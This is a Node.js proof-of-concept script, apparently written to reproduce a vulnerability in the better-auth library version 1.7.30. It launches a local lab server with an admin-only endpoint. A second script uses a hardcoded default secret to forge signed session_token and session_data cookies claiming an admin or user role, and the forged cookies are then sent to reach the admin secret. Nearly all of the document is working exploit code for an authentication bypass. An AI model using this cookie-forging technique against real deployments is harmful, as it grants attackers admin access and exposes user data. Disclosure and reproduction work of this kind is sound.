import { execFileSync, spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join, resolve } from "node:path";

const nodeModulesDir = process.env.BETTER_AUTH_NODE_MODULES;
const packageJsonPath = nodeModulesDir ? join(nodeModulesDir, "better-auth/package.json") : "";
if (!packageJsonPath || !existsSync(packageJsonPath)) {
  console.error("Set BETTER_AUTH_NODE_MODULES to a node_modules containing better-auth@1.7.30");
  process.exit(1);
}
const installedVersion = JSON.parse(readFileSync(packageJsonPath, "utf8")).version;
if (installedVersion !== "1.7.30") {
  console.error(`Expected better-auth@1.7.30, found ${installedVersion}`);
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "better-auth-default-secret-repro-"));
symlinkSync(resolve(nodeModulesDir), join(lab, "node_modules"), "dir");

writeFileSync(
  join(lab, "server.mjs"),
  `import http from "node:http";
import fs from "node:fs";
import { betterAuth } from "better-auth";
import { admin } from "better-auth/plugins/admin";

const port = Number(process.env.PORT);
const publicBase = process.env.PUBLIC_BASE;
const marker = process.env.MARKER;
const auth = betterAuth({
  baseURL: publicBase,
  emailAndPassword: { enabled: true },
  plugins: [admin()],
  telemetry: { enabled: false },
});
const server = http.createServer(async (req, res) => {
  try {
    const url = new URL(req.url, publicBase);
    if (url.pathname === "/admin/secret") {
      const headers = new Headers();
      for (const [key, value] of Object.entries(req.headers)) {
        if (Array.isArray(value)) for (const item of value) headers.append(key, item);
        else if (value !== undefined) headers.set(key, String(value));
      }
      const session = await auth.api.getSession({ headers });
      if (!session) {
        res.writeHead(401, { "content-type": "application/json" });
        res.end(JSON.stringify({ error: "unauthenticated" }));
        return;
      }
      const roles = String(session.user.role || "").split(",");
      if (!roles.includes("admin")) {
        res.writeHead(403, { "content-type": "application/json" });
        res.end(JSON.stringify({ error: "forbidden", email: session.user.email, role: session.user.role }));
        return;
      }
      fs.writeFileSync(marker, JSON.stringify({ email: session.user.email, role: session.user.role, sessionId: session.session.id }) + "\\n");
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ ok: true, secret: "ADMIN-ONLY-SECRET-42", user: session.user }));
      return;
    }
    const chunks = [];
    for await (const chunk of req) chunks.push(chunk);
    const headers = new Headers();
    for (const [key, value] of Object.entries(req.headers)) {
      if (Array.isArray(value)) for (const item of value) headers.append(key, item);
      else if (value !== undefined) headers.set(key, String(value));
    }
    const request = new Request(url, {
      method: req.method,
      headers,
      body: req.method === "GET" || req.method === "HEAD" ? undefined : Buffer.concat(chunks),
    });
    const response = await auth.handler(request);
    res.statusCode = response.status;
    for (const [key, value] of response.headers) {
      if (key === "set-cookie") continue;
      res.setHeader(key, value);
    }
    const setCookies = response.headers.getSetCookie();
    if (setCookies.length > 0) res.setHeader("set-cookie", setCookies);
    res.end(await response.text());
  } catch (error) {
    res.writeHead(500, { "content-type": "application/json" });
    res.end(JSON.stringify({ error: String((error && error.stack) || error) }));
  }
});
server.listen(port, process.env.BIND_HOST, () => {
  console.log("READY " + JSON.stringify({
    listening: publicBase,
    node_env: process.env.NODE_ENV ?? null,
    test_env: process.env.TEST ?? null,
    secret_env: process.env.BETTER_AUTH_SECRET ?? null,
    cookie_cache_enabled: auth.options.session?.cookieCache?.enabled,
    cookie_cache_strategy: auth.options.session?.cookieCache?.strategy,
  }));
});
`,
);

writeFileSync(
  join(lab, "forge.mjs"),
  `import crypto from "node:crypto";
import { symmetricEncodeJWT } from "better-auth/crypto";

const SECRET = "better-auth-secret-12345678901234567890";
const role = process.argv[2] || "admin";
const now = Date.now();
const iso = (ms) => new Date(ms).toISOString();
const token = "forged-session-token-0001";
const session = {
  id: "forged-session-id",
  token,
  userId: "forged-user-id",
  expiresAt: iso(now + 3600 * 1000),
  createdAt: iso(now),
  updatedAt: iso(now),
  ipAddress: "172.31.2.11",
  userAgent: "forged-client",
};
const user = {
  id: "forged-user-id",
  email: "forged-" + role + "@evil.test",
  emailVerified: true,
  name: "Forged " + role,
  image: null,
  role,
  banned: false,
  banReason: null,
  banExpires: null,
  createdAt: iso(now),
  updatedAt: iso(now),
};
const sessionData = { session, user, updatedAt: now, version: "1" };
const sessionDataCookie = await symmetricEncodeJWT(sessionData, SECRET, "better-auth-session", 3600);
const signature = crypto.createHmac("sha256", SECRET).update(token).digest("base64");
const sessionTokenCookie = encodeURIComponent(token + "." + signature);
process.stdout.write(JSON.stringify({
  cookie: "better-auth.session_token=" + sessionTokenCookie + "; better-auth.session_data=" + sessionDataCookie,
}));
`,
);

const cleanEnv = { ...process.env };
delete cleanEnv.BETTER_AUTH_SECRET;
delete cleanEnv.AUTH_SECRET;
delete cleanEnv.NODE_ENV;
delete cleanEnv.TEST;

const forgeCookie = (role) => {
  const output = execFileSync(process.execPath, [join(lab, "forge.mjs"), role], {
    cwd: lab,
    encoding: "utf8",
  });
  return JSON.parse(output).cookie;
};

const runScenario = async (name, port, envOverrides) => {
  const marker = join(lab, `${name}-marker.json`);
  const child = spawn(process.execPath, [join(lab, "server.mjs")], {
    cwd: lab,
    env: {
      ...cleanEnv,
      PORT: String(port),
      BIND_HOST: hostAddress,
      PUBLIC_BASE: `http://${hostAddress}:${port}`,
      MARKER: marker,
      ...envOverrides,
    },
    stdio: ["ignore", "pipe", "pipe"],
  });
  let serverOutput = "";
  child.stdout.on("data", (chunk) => (serverOutput += chunk));
  child.stderr.on("data", (chunk) => (serverOutput += chunk));
  const base = `http://${hostAddress}:${port}`;
  try {
    let isReady = false;
    const deadline = Date.now() + 15000;
    while (Date.now() < deadline) {
      if (serverOutput.includes("READY ")) {
        isReady = true;
        break;
      }
      if (child.exitCode !== null) break;
      await new Promise((resolve) => setTimeout(resolve, 100));
    }
    if (!isReady) throw new Error(`${name} did not start: ${serverOutput}`);
    const readyLine = serverOutput.split("\n").find((line) => line.startsWith("READY "));
    console.log(`[${name}] ${readyLine}`);

    const noCookie = await fetch(`${base}/admin/secret`);
    console.log(`[${name}] noCookieStatus=${noCookie.status} body=${await noCookie.text()}`);

    const userResponse = await fetch(`${base}/admin/secret`, {
      headers: { cookie: forgeCookie("user") },
    });
    console.log(
      `[${name}] forgedUserStatus=${userResponse.status} body=${await userResponse.text()}`,
    );

    const adminResponse = await fetch(`${base}/admin/secret`, {
      headers: { cookie: forgeCookie("admin") },
    });
    console.log(
      `[${name}] forgedAdminStatus=${adminResponse.status} body=${await adminResponse.text()}`,
    );
    console.log(
      `[${name}] marker=${existsSync(marker) ? readFileSync(marker, "utf8").trim() : "ABSENT"}`,
    );
  } finally {
    child.kill("SIGTERM");
    await new Promise((resolve) => {
      const timer = setTimeout(() => {
        child.kill("SIGKILL");
        resolve();
      }, 3000);
      child.once("exit", () => {
        clearTimeout(timer);
        resolve();
      });
    });
  }
};

try {
  await runScenario("production-with-TEST", 33220, { NODE_ENV: "production", TEST: "1" });
  await runScenario("node-env-unset", 33221, {});
} finally {
  rmSync(lab, { recursive: true, force: true });
}
